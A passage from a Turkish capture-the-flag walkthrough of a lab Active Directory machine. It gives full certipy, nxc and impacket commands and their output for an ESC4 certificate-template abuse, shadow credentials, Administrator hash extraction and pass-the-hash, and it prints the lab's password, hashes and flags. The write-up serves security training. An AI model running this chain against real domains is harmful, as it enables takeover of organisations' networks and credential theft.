**Neden ESC4:** `certipy-ad find -vulnerable` sertifika şablonlarını otomatik olarak bilinen ESC zafiyet sınıflarına (ESC1-ESC16) karşı tarar. `ca_svc`, `Cert Publishers` grubunun bir üyesi ve bu grup `DunderMifflinAuthentication` şablonu üzerinde `FullControl`/`WriteOwner`/`WriteDacl` sahibi. Yani şablonun **ayarlarını istediğimiz gibi değiştirebiliyoruz** — bunu, şablonu ESC1'e benzer şekilde (serbest SAN + istemci kimlik doğrulama) yapılandırıp `Administrator` adına sertifika almaya çevireceğiz.

---

## 13. ESC4 Exploit — Administrator Sertifikası Alma

**Adım 1 - Shadow Credentials ile `ca_svc`'nin NT hash'ini doğrula / TGT al:**
```bash
certipy-ad shadow auto -u ryan@sequel.htb -p 'WqSZAF6CysDQbGb3' -dc-ip 10.129.232.128 -target DC01.sequel.htb -account ca_svc
```

```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'ca_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '9f426d472fd549d08e7d2b5197188010'
[*] Adding Key Credential with device ID '9f426d472fd549d08e7d2b5197188010' to the Key Credentials for 'ca_svc'
[*] Successfully added Key Credential with device ID '9f426d472fd549d08e7d2b5197188010' to the Key Credentials for 'ca_svc'
[*] Authenticating as 'ca_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ca_svc@sequel.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': 3b181b914e7a9d5508ea1e20bc2b7fce
```

**Neden:** Shadow Credentials tekniği, hedef hesaba geçici bir "Key Credential" (sertifika tabanlı kimlik) ekleyip bununla Kerberos TGT alıyor, ardından NT hash'i çözüyor ve eklediği geçici credential'ı geri alıyor (temiz bırakıyor). Bu, `ca_svc` üzerinde zaten `GenericAll`/`WriteOwner` benzeri yetkimiz olduğu için mümkün.

```bash
export KRB5CCNAME=/home/kali/ca_svc.ccache
```

**Neden:** Elde ettiğimiz Kerberos ticket'ını (`.ccache`) sonraki `certipy` komutlarının Kerberos kimlik doğrulamasında (`-k` parametresi) kullanabilmesi için ortam değişkenine atıyoruz.

**Adım 2 - `DunderMifflinAuthentication` şablonunu ESC1 tarzında yeniden yapılandır (`Enrollee Supplies Subject`'i açarak serbest SAN belirlemeyi mümkün kıl):**
```bash
certipy-ad template -k -target DC01.sequel.htb -dc-ip 10.129.232.128 -template DunderMifflinAuthentication -write-default-configuration
```

```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'DunderMifflinAuthentication.json'
[*] Wrote current configuration for 'DunderMifflinAuthentication' to 'DunderMifflinAuthentication.json'
[*] Updating certificate template 'DunderMifflinAuthentication'
[*] Replacing:
[*]     nTSecurityDescriptor: b'\x01\x00\x04\x9cD\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x02\x000\x00\x02\x00\x00\x00\x00\x00\x14\x00\xff\x01\x0f\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x00\x00\x14\x00\x94\x00\x02\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00'
[*]     flags: 66104
[*]     pKIDefaultKeySpec: 2
[*]     pKIKeyUsage: b'\x86\x00'
[*]     pKIMaxIssuingDepth: -1
[*]     pKICriticalExtensions: ['2.5.29.19', '2.5.29.15']
[*]     pKIExpirationPeriod: b'\x00@9\x87.\xe1\xfe\xff'
[*]     pKIExtendedKeyUsage: ['1.3.6.1.5.5.7.3.2']
[*]     pKIDefaultCSPs: ['2,Microsoft Base Cryptographic Provider v1.0', '1,Microsoft Enhanced Cryptographic Provider v1.0']
[*]     msPKI-Enrollment-Flag: 0
[*]     msPKI-Private-Key-Flag: 16
[*]     msPKI-Certificate-Name-Flag: 1
[*]     msPKI-Certificate-Application-Policy: ['1.3.6.1.5.5.7.3.2']
[*] Successfully updated 'DunderMifflinAuthentication'
```

**Neden:** `-write-default-configuration` komutu, Certipy'nin standart ESC1-uyumlu zafiyetli şablon ayarlarını (serbest SAN tanımlama + client authentication) uyguluyor; mevcut ayarlar önce `.json` olarak yedekleniyor ki sonradan geri alınabilsin (temiz bırakmak için).

**Adım 3 - Şablon üzerinden `Administrator` kimliğiyle sertifika iste:**
```bash
certipy-ad req -k -target DC01.sequel.htb -dc-ip 10.129.232.128 -ca sequel-DC01-CA -template DunderMifflinAuthentication -upn Administrator@sequel.htb -ns 10.129.232.128 -dns 10.129.232.128
```

```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with multiple identities
    UPN: 'Administrator@sequel.htb'
    DNS Host Name: '10.129.232.128'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator_10.pfx'
[*] Wrote certificate and private key to 'administrator_10.pfx'
```

**Neden önemli:** Şablonu zafiyetli hale getirdikten sonra, kendi seçtiğimiz bir UPN (`Administrator@sequel.htb`) ile sertifika talep edebiliyoruz — bu, ESC4'ün açtığı yoldan ESC1 stili bir istismar. Sertifika artık `Administrator` kimliğini taşıyor.

**Adım 4 - Sertifikayla kimlik doğrulayıp Administrator'ın NT hash'ini al:**
```bash
certipy-ad auth -pfx administrator_10.pfx -username Administrator -domain sequel.htb -dc-ip 10.129.232.128
```

```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@sequel.htb'
[*]     SAN DNS Host Name: '10.129.232.128'
[*] Found multiple identities in certificate
[*] Using identity: UPN: Administrator@sequel.htb
[*] Using principal: 'administrator@sequel.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:7a8d4e04986afa8ed4060f75e5a0b3ff
```

**Neden:** PKINIT (sertifika tabanlı Kerberos kimlik doğrulama) ile bu sertifikayı kullanarak `Administrator` olarak TGT alıyoruz ve bu TGT'den `Administrator`'ın NT hash'ini çıkarıyoruz — artık domain üzerinde en yüksek yetkiye sahip hesabın hash'i elimizde.

```bash
nxc smb 10.129.232.128 -u Administrator -H '7a8d4e04986afa8ed4060f75e5a0b3ff'
```

```text
SMB         10.129.232.128  445    DC01             [+] sequel.htb\Administrator:7a8d4e04986afa8ed4060f75e5a0b3ff (Pwn3d!)
```

**Neden:** Hash'in geçerli olduğunu ve `Administrator` olarak tam yetkili erişim sağladığını doğruluyoruz (`Pwn3d!` etiketi).

---

## 14. Pass-the-Hash ve Root Flag

```bash
impacket-wmiexec -hashes 'aad3b435b51404eeaad3b435b51404ee:7a8d4e04986afa8ed4060f75e5a0b3ff' sequel.htb/Administrator@10.129.232.128
```

**Neden:** NT hash'i elimizde olduğu için düz metin parolaya ihtiyacımız yok — **Pass-the-Hash** tekniğiyle doğrudan hash kullanarak `Administrator` olarak kimlik doğruluyoruz ve `wmiexec` ile komut çalıştırma erişimi alıyoruz.

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
C:\>cd Users\Administrator\Desktop
C:\Users\Administrator\Desktop>dir
 Volume in drive C has no label.
 Volume Serial Number is 3705-289D

 Directory of C:\Users\Administrator\Desktop

01/04/2025  07:58 AM    <DIR>          .
01/04/2025  07:58 AM    <DIR>          ..
12/02/2026  07:41 AM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   3,806,220,288 bytes free

C:\Users\Administrator\Desktop>type root.txt
866963cf7e5061483285be9f686be3f8
```

**User Flag:** `4a217e150b22df5267f5b355c950375d`
**Root Flag:** `866963cf7e5061483285be9f686be3f8`
